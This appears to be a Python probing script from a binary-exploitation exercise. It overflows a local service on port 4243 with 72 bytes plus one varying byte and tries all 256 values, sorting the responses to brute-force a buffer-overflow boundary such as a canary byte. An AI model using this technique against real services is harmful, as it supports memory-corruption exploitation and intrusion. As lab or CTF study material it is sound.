import socket, sys
def classify(suffix):
    s=socket.socket(); s.settimeout(0.3)
    try: s.connect(("127.0.0.1",4243))
    except: return "noconn"
    try: s.recv(4096)
    except: pass
    try: s.sendall(b"A"*72+suffix)
    except: s.close(); return "senderr"
    out=b""
    try:
        while True:
            d=s.recv(4096)
            if not d: break
            out+=d
    except socket.timeout: out+=b"<T>"
    except: pass
    s.close()
    if b"unauthorized" in out: return "SURVIVE"
    if b"<T>" in out: return "HANG:"+repr(out[:40])
    if b"Input received" in out: return "crash"
    return "other:"+repr(out[:40])
# baseline: no overwrite (just 72) and full-8 bad
print("len72only:", classify(b"")); sys.stdout.flush()
res={}
for b in range(256):
    c=classify(bytes([b]))
    res.setdefault(c.split(':')[0],[]).append(b)
    if c.startswith(("SURVIVE","HANG","other")):
        print("byte %02x -> %s"%(b,c)); sys.stdout.flush()
for k,v in res.items():
    print("%s: %d values"%(k,len(v))); sys.stdout.flush()
